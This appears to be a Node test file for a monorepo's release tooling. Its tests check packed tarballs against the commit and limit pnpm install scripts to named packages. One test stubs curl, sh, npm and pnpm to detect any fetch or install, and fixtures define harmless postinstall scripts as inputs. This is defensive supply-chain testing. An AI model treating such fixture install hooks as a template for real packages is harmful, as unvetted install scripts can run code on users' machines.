// (dist/) is in the checkout only, as the verify job's build leaves it. `change` edits the packed files or the checkout after the commit.
function componentJudgedWorld(change = () => {}) {
  const root = fs.realpathSync(scratch());
  const folder = path.join(root, 'modules/comp');
  const committed = {
    name: '@listen-fire/comp', version: '1.0.0', license: 'Apache-2.0', main: 'index.ts', files: ['dist', 'CHANGELOG.md'], publishTo: 'ghcr.io/acme/comp',
    lf: { name: '@lf/comp', component: 'dist/comp.wasm' }, publishConfig: { access: 'public', main: './dist/index.js', types: './dist/index.d.ts' },
  };
  put(root, 'LICENSE', 'the root licence\n');
  put(folder, 'package.json', JSON.stringify(committed));
  put(folder, 'CHANGELOG.md', '# comp\n');
  put(folder, 'index.ts', 'export {};\n');
  git(root, 'init', '--quiet', '--initial-branch=main');
  git(root, 'add', '.');
  git(root, '-c', 'user.name=Test', '-c', 'user.email=test@example.invalid', 'commit', '--quiet', '-m', 'the release');
  put(folder, 'dist/comp.wasm', '\0asm built');
  put(folder, 'dist/index.js', '1');
  const files = new Map([
    ['package.json', Buffer.from(JSON.stringify(packedManifestOf(committed)))], ['CHANGELOG.md', Buffer.from('# comp\n')], ['LICENSE', Buffer.from('the root licence\n')],
    ['dist/comp.wasm', Buffer.from('\0asm built')], ['dist/index.js', Buffer.from('1')],
  ]);
  const component = { inside: 'dist/comp.wasm', bytes: fs.readFileSync(path.join(folder, 'dist/comp.wasm')) };
  change({ files, committed, folder, root, component });
  return { folder, files, component };
}

test('judge, for a module with a component: the packed file is the commit, its lf block compared as any field, and its component the file the check built; committed files are read from the commit, since the build ran in the same checkout', () => {
  assert.deepEqual(problemsWith(componentJudgedWorld()), []);
  const packedWith = (edit) => ({ files }) => files.set('package.json', Buffer.from(JSON.stringify(edit(JSON.parse(files.get('package.json').toString())))));
  const refused = [
    ['a changed lf block', packedWith((packed) => ({ ...packed, lf: { ...packed.lf, component: 'dist/other.wasm' } })), /package\.json field "lf" is \{"name":"@lf\/comp","component":"dist\/other\.wasm"\} in the file/],
    ['a different version', packedWith((packed) => ({ ...packed, version: '2.0.0' })), /field "version" is "2\.0\.0"/],
    ['another component', ({ files }) => files.set('dist/comp.wasm', Buffer.from('\0asm another build')), /package\/dist\/comp\.wasm differs from modules\/comp\/dist\/comp\.wasm, the component the check built/],
    ['no component', ({ files }) => files.delete('dist/comp.wasm'), /holds no package\/dist\/comp\.wasm, the component the check built/],
    ['a committed file the build rewrote in the checkout, packed as rewritten', ({ files, folder }) => {
      put(folder, 'CHANGELOG.md', '# comp, rewritten by the build\n');
      files.set('CHANGELOG.md', Buffer.from('# comp, rewritten by the build\n'));
    }, /package\/CHANGELOG\.md differs from the committed modules\/comp\/CHANGELOG\.md/],
    ['a file the build added beside the committed ones', ({ files, folder }) => {
      put(folder, 'extra.js', 'x');
      files.set('extra.js', Buffer.from('x'));
    }, /package\/extra\.js is neither a file of modules\/comp at this commit \(HEAD\) nor under dist\//],
    ['a list, which a module with a component does not carry', ({ files }) => files.set('npm-shrinkwrap.json', Buffer.from('{}')), /package\/npm-shrinkwrap\.json is neither a file of modules\/comp at this commit/],
    ['a LICENSE that is not the committed root one', ({ files, root }) => {
      put(root, 'LICENSE', 'changed in the checkout\n');
      files.set('LICENSE', Buffer.from('changed in the checkout\n'));
    }, /package\/LICENSE differs from the committed LICENSE of the repository root/],
  ];
  for (const [what, change, said] of refused) assert.match(problemsWith(componentJudgedWorld(change)).join('\n'), said, what);
});

test('judge-packed.mjs --component, run as the verify job runs it: a clean file passes and says so; a refused one names each problem and keeps nothing; a component outside dist/ is a usage error', () => {
  const { folder, files } = componentJudgedWorld();
  const packed = path.join(folder, '..', '..', 'comp.tgz');
  const write = (map) => fs.writeFileSync(packed, rawTarball([...map].map(([name, body]) => ({ name: `package/${name}`, body: body.toString('latin1') }))));
  write(files);
  const judgeRun = (component) => spawnSync(process.execPath, [path.join(here, 'judge-packed.mjs'), folder, packed, '--component', component], { cwd: path.dirname(packed), encoding: 'utf8' });
  const clean = judgeRun(path.join(folder, 'dist/comp.wasm'));
  assert.equal(clean.status, 0, clean.stderr);
  assert.match(clean.stdout, /^comp\.tgz: 5 files, each committed or under dist\/, dist\/comp\.wasm the component the check built; its package\.json is the committed one\.$/m);
  files.set('dist/comp.wasm', Buffer.from('\0asm another build'));
  write(files);
  const refused = judgeRun(path.join(folder, 'dist/comp.wasm'));
  assert.equal(refused.status, 1, refused.stdout);
  assert.match(refused.stderr, /^Expected comp\.tgz to hold only what modules\/comp commits and its build under dist\/, the component the check built among it:\n {2}package\/dist\/comp\.wasm differs/);
  assert.match(refused.stderr, /Nothing is kept\.$/m);
  const outside = judgeRun(path.join(folder, 'index.ts'));
  assert.equal(outside.status, 2, outside.stderr);
  assert.match(outside.stderr, /Expected --component to name the component under/);
});

test('the CONTRIBUTING of a module with a component describes the release in five jobs: the push by push-component.sh, with no npm right, before the npm step, which runs three actions, git, Node, npm and the repository\'s scripts; and the known limit of the installer', () => {
  const text = fs.readFileSync(path.join(here, 'templates/CONTRIBUTING.md'), 'utf8');
  assert.doesNotMatch(text, /Pushing the tag runs the check again/);
  for (const said of [
    'Pushing the tag runs five jobs',
    "The judge job runs three actions (`actions/checkout`, `actions/setup-node`, which downloads Node itself, and `actions/download-artifact`), each pinned by commit hash on its `uses:` line, with the version that hash was on 2026-12-21 in the comment after it (a newer version is taken by changing the hash by hand), then git, Node and this repository's scripts; it installs no package, runs no installer, installs no listen-fire and restores no cache.",
    'The judge does not cover the built files: the WebAssembly file and anything under `dist/` are the word of the verify job that built them.',
    'with `scripts/push-component.sh`, which prints the line for the modules list. It can read the repository and write its packages. It holds no npm right and does not wait for an approval.',
    'The publish job starts once the WebAssembly file is in the registry.',
    'It downloads the files the verify job uploaded with `actions/download-artifact`',
    'It runs three actions (`actions/checkout`, `actions/setup-node`, which downloads Node itself with the npm it bundles, and `actions/download-artifact`), each pinned by commit hash on its `uses:` line as above, then git, Node, npm and this repository\'s scripts; it installs no package and runs no installer.',
    'when the owner has given the `release` environment required reviewers (a setting of the repository on GitHub, which the export does not make)',
    '`scripts/judge-packed.mjs --component`',
    'this repository holds no checksum of its installer',
    'A rerun of the push-component job finds the same file in the registry and passes',
    'The log of the push-component job on GitHub holds it',
  ]) assert.ok(text.includes(said), `CONTRIBUTING.md says: ${said}`);
  assert.doesNotMatch(text, /\b(secure|safe|isolated|protected)\b/i);
});

test('check-module.sh refuses, before any install, a root package.json without pnpm.onlyBuiltDependencies and a root or module install script, by name', () => {
  const target = path.join(scratch(), 'out');
  moveModule(options(makeMainCheckout(), makeTemplate(), target), quiet);
  const stubs = path.join(scratch(), 'bin');
  const record = path.join(stubs, '..', 'calls');
  for (const name of ['corepack', 'pnpm', 'npm', 'curl', 'sh']) put(stubs, name, `#!/bin/bash\necho "${name} $*" >> "${record}"\nexit 1\n`);
  for (const name of fs.readdirSync(stubs)) fs.chmodSync(path.join(stubs, name), 0o755);
  const check = () => spawnSync('/bin/bash', ['scripts/check-module.sh', 'modules/foo'], { cwd: target, encoding: 'utf8', env: { ...process.env, PATH: `${stubs}:${path.dirname(process.execPath)}:/usr/bin:/bin` } });
  const edit = (file, change) => fs.writeFileSync(path.join(target, file), `${JSON.stringify(change(JSON.parse(fs.readFileSync(path.join(target, file), 'utf8'))), null, 2)}\n`);
  edit('package.json', ({ pnpm: { onlyBuiltDependencies: _list, ...pnpm } = {}, ...rest }) => ({ ...rest, pnpm, scripts: { ...rest.scripts, postinstall: 'node x.js' } }));
  edit('modules/foo/package.json', (pkg) => ({ ...pkg, scripts: { ...pkg.scripts, prepare: 'node y.js' } }));
  const refused = check();
  assert.notEqual(refused.status, 0);
  assert.match(refused.stderr, /Expected install scripts to run only for the packages pnpm\.onlyBuiltDependencies names; the root package\.json has no list pnpm\.onlyBuiltDependencies .*; the root package\.json has a postinstall script, which pnpm runs on install whatever the list says; its package\.json has a prepare script/);
  assert.ok(!fs.existsSync(record), 'nothing was installed or fetched');
});

// ---- install scripts: only the packages the repository names ---------------------------------------------------------------------------

test('install scripts: a module with no entry names no package, a named one is read in name order with its reason, and a malformed entry is refused', () => {
  assert.deepEqual(installScriptsFor('foo', { table: {} }), {});
  assert.deepEqual(installScriptsFor('foo', { table: { foo: { zlib: 'z', '@scope/a': 'a' } } }), { '@scope/a': 'a', zlib: 'z' });
  assert.deepEqual(installScriptsFor('slack', {}), { 'better-sqlite3': "the test fake keeps its state in SQLite, and its native part is built by the package's install script" }, 'the data file names the one package slack needs');
  for (const bad of [{}, [], 'better-sqlite3', { 'better-sqlite3': '' }, { 'better-sqlite3': 3 }, { 'Bad Name': 'why' }]) refusal(() => installScriptsFor('foo', { table: { foo: bad } }), /install-scripts\.json gives foo an entry that is not/);
});

test('install scripts: the move writes pnpm.onlyBuiltDependencies into the root package.json (empty by default), and the written pages say which run and that no other does', () => {
  const none = makeMainCheckout();
  const emptied = path.join(scratch(), 'out');
  moveModule(options(none, makeTemplate(), emptied), quiet);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(emptied, 'package.json'), 'utf8')).pnpm.onlyBuiltDependencies, []);
  assert.match(fs.readFileSync(path.join(emptied, 'CONTRIBUTING.md'), 'utf8'), /No package's install script runs\./);
  const named = path.join(scratch(), 'out');
  const said = [];
  moveModule(options(makeMainCheckout(), makeTemplate(), named, { installScriptsTable: { foo: { 'native-thing': 'the test fake needs its native part' } } }), (line) => said.push(line));
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(named, 'package.json'), 'utf8')).pnpm.onlyBuiltDependencies, ['native-thing']);
  const page = fs.readFileSync(path.join(named, 'CONTRIBUTING.md'), 'utf8');
  assert.match(page, /Only the install scripts of this package run, named in `pnpm\.onlyBuiltDependencies` of the root `package\.json`, and no other package's does: `native-thing` \(the test fake needs its native part\)\./);
  assert.doesNotMatch(page, /\b(secure|safe|isolated|protected)\b/i);
  assert.ok(said.some((line) => line.includes('install scripts: pnpm.onlyBuiltDependencies names native-thing')), said.join('\n'));
  assert.equal(installScriptsSentence({ a: 'x', b: 'y' }), "Only the install scripts of these packages run, named in `pnpm.onlyBuiltDependencies` of the root `package.json`, and no other package's does: `a` (x); `b` (y).");
});

test('install scripts: no script of the check or the offline proof turns install scripts off for every package, and the install of each relies on the list', () => {
  for (const file of ['check-module.sh', 'offline-install.sh']) {
    const text = fs.readFileSync(path.join(here, file), 'utf8');
    assert.doesNotMatch(text.replace(/^\s*#.*$/gm, ''), /pnpm install[^\n]*--ignore-scripts/, `${file} installs with install scripts off for every package, so the named ones would not build`);
    assert.match(text, /pnpm install (--frozen-lockfile|--offline)/);
  }
});

test('install scripts: a module whose own package.json holds an install script is refused by name, since pnpm runs those whatever the list says', () => {
  const text = '{\n  "scripts": {\n    "build": "x",\n    "postinstall": "node x.js"\n  }\n}\n';
  refusal(() => refuseOwnInstallScripts(JSON.parse(text), { file: 'modules/foo/package.json', text }), /modules\/foo\/package\.json line 4: scripts\.postinstall is a script pnpm runs when it installs the repository/);
  refuseOwnInstallScripts({ scripts: { build: 'x', test: 'y' } }, { file: 'f', text: '' });
  refuseOwnInstallScripts({}, { file: 'f', text: '' });
});

// pnpm 9.5.0 (what the written repository pins) on a fixture workspace and a frozen, offline install: two packages with a postinstall that writes a marker.
const pnpmFixture = (named) => {
  const root = fs.realpathSync(scratch());
  for (const dep of ['named', 'unnamed']) {
    const dir = path.join(root, 'pk', dep);
    put(dir, 'package.json', JSON.stringify({ name: `dep-${dep}`, version: '1.0.0', scripts: { postinstall: `node -e "require('fs').writeFileSync(process.env.INIT_CWD + '/marker-${dep}.txt', 'ran')"` } }));
    execFileSync('npm', ['pack', '--offline', '--silent', '--pack-destination', path.join(root, 'pk')], { cwd: dir, env: { ...process.env, HOME: root, npm_config_cache: path.join(root, 'npm-cache') }, stdio: 'ignore' });
  }
  const ws = path.join(root, 'ws');
  put(ws, 'package.json', JSON.stringify({ name: 'r', private: true, packageManager: 'pnpm@9.5.0', pnpm: { onlyBuiltDependencies: named } }));
  put(ws, 'pnpm-workspace.yaml', 'packages:\n  - modules/*\n');
  put(ws, 'modules/m/package.json', JSON.stringify({ name: 'm', version: '1.0.0', dependencies: { 'dep-named': 'file:../../../pk/dep-named-1.0.0.tgz', 'dep-unnamed': 'file:../../../pk/dep-unnamed-1.0.0.tgz' } }));
  const env = { ...process.env, HOME: root, CI: 'true', npm_config_store_dir: path.join(root, 'store'), npm_config_cache: path.join(root, 'cache'), COREPACK_ENABLE_NETWORK: '0', COREPACK_HOME: process.env.COREPACK_HOME ?? path.join(os.homedir(), '.cache/node/corepack') };
  const pnpm = (...args) => spawnSync('corepack', ['pnpm', ...args], { cwd: ws, env, encoding: 'utf8' });
  return { ws, pnpm };
};

test('install scripts: a frozen install runs the install script of a package the root names and no other package\'s', (t) => {
  const { ws, pnpm } = pnpmFixture(['dep-named']);
  if (pnpm('--version').status !== 0) return t.skip('corepack has no pnpm 9.5.0 on this machine and fetches none');
  const made = pnpm('install', '--offline', '--lockfile-only');
  assert.equal(made.status, 0, made.stderr);
  const run = pnpm('install', '--offline', '--frozen-lockfile');
  assert.equal(run.status, 0, run.stdout + run.stderr);
  assert.equal(fs.readFileSync(path.join(ws, 'marker-named.txt'), 'utf8'), 'ran', 'the named package\'s install script ran');
  assert.equal(fs.existsSync(path.join(ws, 'marker-unnamed.txt')), false, 'the unnamed package\'s install script did not run');
  assert.match(run.stdout, /build scripts that were ignored: dep-unnamed/);
});

test('install scripts: an empty list runs no install script at all in a frozen install', (t) => {
  const { ws, pnpm } = pnpmFixture([]);
  if (pnpm('--version').status !== 0) return t.skip('corepack has no pnpm 9.5.0 on this machine and fetches none');
  assert.equal(pnpm('install', '--offline', '--lockfile-only').status, 0);
  const run = pnpm('install', '--offline', '--frozen-lockfile');
  assert.equal(run.status, 0, run.stdout + run.stderr);
  assert.deepEqual(fs.readdirSync(ws).filter((file) => file.startsWith('marker-')), []);
});

test('pack: a Node module whose list names a package its shrinkwrap lists is refused by name, and one named only for its tests passes', () => {
  const named = packModule(packRoot({ shrinkwrap: goodShrinkwrap(), rootPackage: { name: 'r', pnpm: { onlyBuiltDependencies: ['aws'] } } }));
  assert.equal(named.status, 1);
  assert.match(named.stderr, /names aws in pnpm\.onlyBuiltDependencies, so its install script must run, and npm-shrinkwrap\.json lists aws as a package the module installs: listen-fire add installs a Node module with every install script off, so aws would not work there/);
  const forTests = packModule(packRoot({ shrinkwrap: goodShrinkwrap(), rootPackage: { name: 'r', pnpm: { onlyBuiltDependencies: ['better-sqlite3'] } } }));
  assert.equal(forTests.status, 0, forTests.stderr);
  assert.equal(packModule(packRoot({ shrinkwrap: goodShrinkwrap(), rootPackage: { name: 'r', pnpm: { onlyBuiltDependencies: [] } } })).status, 0);
});
